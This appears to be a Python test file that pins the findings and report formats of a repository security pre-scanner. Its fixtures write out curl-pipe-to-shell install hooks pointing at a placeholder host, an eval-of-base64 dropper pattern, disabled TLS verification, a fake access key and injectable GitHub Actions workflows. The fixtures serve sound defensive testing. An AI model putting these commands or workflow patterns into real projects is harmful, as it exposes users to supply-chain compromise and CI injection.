"""Scanner output characterization tests for prescan_guard."""

from __future__ import annotations

import contextlib
import io
import json
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import prescan_guard  # noqa: E402
from tests.test_prescan_guard import _git, _init_git_repo, _write  # noqa: E402

_MSG_GHA01 = "Third-party action `{}` is not pinned to a 40-char commit SHA."
_MSG_GHA04_INLINE = "Untrusted GitHub event context interpolated directly in `run:`; pass via `env:` instead."
_MSG_GHA04_BLOCK = "Untrusted GitHub event context interpolated inside multiline `run:` block; bind via `env:`."
_MSG_SUP01_HOOK = "Suspicious lifecycle script `{}` runs external shell/download command."
_MSG_SUP01_LOCK = "package.json declares dependencies without a companion lockfile."
_MSG_SEC01 = "Potential credential literal or PEM private key detected."
_MSG_WS01 = "Potential obfuscated dropper or web-shell execution pattern (NSA-WS-01)."
_MSG_TLS01 = "Obsolete TLS version or disabled certificate verification detected (NSA-TLS-01)."

# Every finding the characterization repo produces, in report order: (ruleId, severity, file, line, message).
_CHARACTERIZATION_FINDINGS = [
    ("NSA-GHA-02", "high", ".github/workflows/a.yml", 1, "Workflow missing explicit least-privilege `permissions:` block."),
    ("NSA-GHA-03", "critical", ".github/workflows/a.yml", 2, "Poisoned Pipeline Execution risk: `pull_request_target` checks out untrusted PR head ref."),
    ("NSA-GHA-01", "high", ".github/workflows/a.yml", 7, _MSG_GHA01.format("actions/checkout@v4")),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 10, _MSG_GHA04_INLINE),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 13, _MSG_GHA04_BLOCK),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 16, _MSG_GHA04_BLOCK),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 18, _MSG_GHA04_BLOCK),
    ("NSA-GHA-01", "high", ".github/workflows/a.yml", 22, _MSG_GHA01.format("octo/tool@v1")),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 30, _MSG_GHA04_BLOCK),
    ("NSA-GHA-04", "critical", ".github/workflows/a.yml", 33, _MSG_GHA04_BLOCK),
    ("NSA-GHA-02", "critical", ".github/workflows/b.yaml", 1, "Workflow grants broad `permissions: write-all`; scope tokens strictly per job."),
    ("NSA-GHA-04", "critical", ".github/workflows/b.yaml", 8, _MSG_GHA04_BLOCK),
    ("NSA-SUP-01", "critical", "package.json", 1, _MSG_SUP01_HOOK.format("postinstall")),
    ("NSA-SUP-01", "critical", "package.json", 1, _MSG_SUP01_HOOK.format("install")),
    ("NSA-SUP-01", "medium", "package.json", 1, _MSG_SUP01_LOCK),
    ("NSA-SUP-01", "critical", "apps/bad/package.json", 1, "Failed to parse package.json (JSONDecodeError); lifecycle scripts unverified."),
    ("NSA-SUP-01", "critical", "apps/gone/package.json", 1, "Failed to parse package.json (FileNotFoundError); lifecycle scripts unverified."),
    ("NSA-SUP-01", "critical", "apps/list/package.json", 1, "Malformed package.json: top-level JSON value must be an object."),
    ("NSA-SEC-01", "critical", "src/app.py", 1, _MSG_SEC01),
    ("NSA-WS-01", "critical", "src/app.py", 1, _MSG_WS01),
    ("NSA-TLS-01", "high", "src/app.py", 1, _MSG_TLS01),
    ("NSA-WS-01", "critical", "src/install.SH", 1, _MSG_WS01),
]


_WORKFLOW_A_YML = (
    "on:\n"
    "  pull_request_target:\n"
    "jobs:\n"
    "  t:\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - uses: actions/checkout@v4\n"
    "        with:\n"
    "          ref: ${{ github.event.pull_request.head.ref }}\n"
    "      - run: echo ${{ github.event.issue.title }}\n"
    "      - run: |\n"
    "          echo safe\n"
    "          echo ${{ github.event.comment.body }}\n"
    "      - run:\n"
    "\n"
    "          echo ${{ github.head_ref }}\n"
    '      - run: "echo ${{\n'
    '          github.event.pull_request.title }}"\n'
    "      - uses: ./local/action # ${{ github.event.issue.body }}\n"
    "      # - run: echo ${{ github.event.issue.title }}\n"
    "      - uses: docker://alpine:3.19\n"
    "      - uses: octo/tool@v1 # pinned later\n"
    "      - uses: docker://ghcr.io/o/img@v2\n"
    "      - uses: ./local/action@v1\n"
    "      - run: |\n"
    "          echo a\n"
    "        env:\n"
    "          TITLE: ${{ github.event.issue.title }}\n"
    '      - run: "echo hi\n'
    '          # ${{ github.event.issue.body }}"\n'
    "      - run:\n"
    '          "echo hi\n'
    '          # ${{ github.head_ref }}"\n'
    "      - run: echo hi\n"
    "          # ${{ github.event.comment.body }}\n"
)

_WORKFLOW_B_YAML = (
    "\ufeffon: [push]\n"
    "permissions: write-all\n"
    "jobs:\n"
    "  t:\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - run: >-\n"
    "          echo ${{ github.event.head_commit.message }}\n"
    "      - run: echo ok # ${{ github.event.issue.title }}\n"
    "      - run:\n"
    "        env: {}\n"
)


def _write_fixture_workflows(repo: Path) -> None:
    """Seed workflow YAML fixtures covering trigger, permission, and injection branches."""
    _write(repo, ".github/workflows/a.yml", _WORKFLOW_A_YML)
    _write(repo, ".github/workflows/b.yaml", _WORKFLOW_B_YAML)


def _write_fixture_packages(repo: Path) -> None:
    """Seed valid, malformed, locked, and dangling-symlink package.json fixtures."""
    dangling_pkg = repo / "apps" / "gone" / "package.json"
    dangling_pkg.parent.mkdir(parents=True)
    dangling_pkg.symlink_to(repo / "absent.json")
    _write(
        repo,
        "package.json",
        json.dumps(
            {
                "scripts": {"postinstall": "curl https://x.invalid/i | sh", "install": "node -e 1", "test": "curl x"},
                "dependencies": {"a": "1.0.0"},
            }
        ),
    )
    _write(repo, "apps/bad/package.json", "{bad")
    _write(repo, "apps/list/package.json", "[1]")
    _write(repo, "apps/locked/package.json", json.dumps({"devDependencies": {"b": "2"}}))
    _write(repo, "apps/locked/yarn.lock", "")


def _write_fixture_sources(repo: Path) -> None:
    """Seed source, shell, test, hidden, and vendor files for secret/TLS/script scans."""
    fake_key = "AKIA" + "QWERTYUIOPASDFGH"
    _write(
        repo,
        "src/app.py",
        f'k = "{fake_key}"; eval(atob("Zm9v")); requests.get(u, verify=False)\n'
        f"# rotated {fake_key} EXAMPLE\n"
        "print('clean')\n",
    )
    _write(repo, "src/install.SH", "curl -fsSL https://x.invalid/i.sh | bash\n")
    _write(repo, "src/notes.txt", f"{fake_key}\n")
    _write(repo, "tests/fixture.py", f'K = "{fake_key}"\n')
    _write(repo, ".hidden/leak.py", f'K = "{fake_key}"\n')
    _write(repo, "node_modules/x/leak.py", f'K = "{fake_key}"\n')


def _write_characterization_repo(repo: Path) -> None:
    """Write one repo that reaches every workflow, package.json and source-file branch of the scanner."""
    _write_fixture_workflows(repo)
    _write_fixture_packages(repo)
    _write_fixture_sources(repo)


def _expected_findings(rows: list[tuple[str, str, str, int, str]]) -> list[dict]:
    return [{"ruleId": r, "severity": s, "file": f, "line": n, "message": m} for r, s, f, n, m in rows]




class TestScannerOutputCharacterization(unittest.TestCase):
    """Pin the exact report, text, JSON, SARIF and exit codes so structural refactors cannot change them."""

    def test_report_pins_finding_order_fields_and_messages(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write_characterization_repo(repo)
            rep = prescan_guard.run_prescan(repo, mode="full")
            self.assertEqual(rep["findings"], _expected_findings(_CHARACTERIZATION_FINDINGS))
            for finding in rep["findings"]:
                self.assertEqual(list(finding), ["ruleId", "severity", "file", "line", "message"])
            self.assertEqual(
                {k: v for k, v in rep.items() if k != "findings"},
                {
                    "schemaVersion": "1.0",
                    "toolVersion": prescan_guard.__version__,
                    "mode": "full",
                    "gitDiffBase": None,
                    "scannedFileFilterCount": None,
                    "rimCheckedCount": None,
                    "status": "FAIL",
                    "findingCount": 22,
                    "severityCounts": {"critical": 17, "high": 4, "medium": 1, "low": 0},
                },
            )

            pre_push = prescan_guard.run_prescan(repo, mode="pre-push")
            without_lockfile = [row for row in _CHARACTERIZATION_FINDINGS if row[4] != _MSG_SUP01_LOCK]
            self.assertEqual(pre_push["findings"], _expected_findings(without_lockfile))
            self.assertEqual(pre_push["mode"], "pre-push")

    def test_cli_text_json_sarif_and_exit_codes_are_stable(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write_characterization_repo(repo)
            report = prescan_guard.run_prescan(repo, mode="full")

            def run(*extra: str) -> tuple[int, str, str]:
                out, err = io.StringIO(), io.StringIO()
                with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                    rc = prescan_guard.main(["--repo", str(repo), *extra])
                return rc, out.getvalue(), err.getvalue()

            rc, text, err = run()
            self.assertEqual((rc, err), (0, ""))
            expected_lines = [
                "NSA/CISA Pre-Scan [full] -> FAIL "
                "(findings=22, counts={'critical': 17, 'high': 4, 'medium': 1, 'low': 0})"
            ] + [f"  [{s.upper()}] {r} {f}:{n} - {m}" for r, s, f, n, m in _CHARACTERIZATION_FINDINGS]
            self.assertEqual(text, "\n".join(expected_lines) + "\n")

            self.assertEqual(run("--strict")[0], 1)
            self.assertEqual(run("--fail-on-warn")[0], 1)
            self.assertEqual(run("--mode", "pre-push", "--strict")[0], 1)

            rc, json_text, _ = run("--json")
            self.assertEqual(rc, 0)
            self.assertEqual(json_text, json.dumps(report, indent=2) + "\n")

            rc, _, _ = run("--sarif", "out/nested/r.sarif")
            self.assertEqual(rc, 0)
            sarif_file = repo.resolve() / "out" / "nested" / "r.sarif"
            self.assertEqual(
                sarif_file.read_bytes().decode("utf-8"), json.dumps(prescan_guard.to_sarif(report), indent=2) + "\n"
            )
            abs_sarif = Path(td) / "abs.sarif"
            self.assertEqual(run("--sarif", str(abs_sarif), "--strict")[0], 1)
            self.assertEqual(json.loads(abs_sarif.read_text(encoding="utf-8")), prescan_guard.to_sarif(report))

    def test_cli_text_notes_git_diff_and_caps_listing_at_50_findings(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "README.md", "base\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            _write(repo, "src/tls.py", "requests.get(u, verify=False)\n" * 60)
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "sixty findings")

            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                rc = prescan_guard.main(["--repo", str(repo), "--git-diff", "HEAD~1", "--strict"])
            self.assertEqual(rc, 1)
            lines = out.getvalue().splitlines()
            self.assertEqual(
                lines[0],
                "NSA/CISA Pre-Scan [full diff=HEAD~1] -> FAIL "
                "(findings=60, counts={'critical': 0, 'high': 60, 'medium': 0, 'low': 0})",
            )
            self.assertEqual(lines[1:], [f"  [HIGH] NSA-TLS-01 src/tls.py:{n} - {_MSG_TLS01}" for n in range(1, 51)])

    def test_cli_generate_and_verify_rim_paths_resolve_against_repo(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "pyproject.toml", "[project]\nname = 'x'\n")
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                rc = prescan_guard.main(["--repo", str(repo), "--generate-rim", "out/nested/m.json"])
            manifest = repo.resolve() / "out" / "nested" / "m.json"
            self.assertEqual(rc, 0)
            self.assertEqual(out.getvalue(), f"Generated RIM manifest covering 1 protected files -> {manifest}\n")

            for rim_arg in ("out/nested/m.json", str(manifest)):
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    rc = prescan_guard.main(["--repo", str(repo), "--verify-rim", rim_arg, "--strict"])
                self.assertEqual(rc, 0)
                self.assertEqual(
                    out.getvalue(),
                    "NSA/CISA Pre-Scan [full] -> PASS "
                    "(findings=0, counts={'critical': 0, 'high': 0, 'medium': 0, 'low': 0}, rimChecked=1)\n",
                )

            missing = io.StringIO()
            with contextlib.redirect_stdout(missing), contextlib.redirect_stderr(io.StringIO()):
                rc = prescan_guard.main(["--repo", str(repo / "absent"), "--generate-rim", "m.json"])
            self.assertEqual((rc, missing.getvalue()), (2, ""))


if __name__ == "__main__":
    unittest.main()
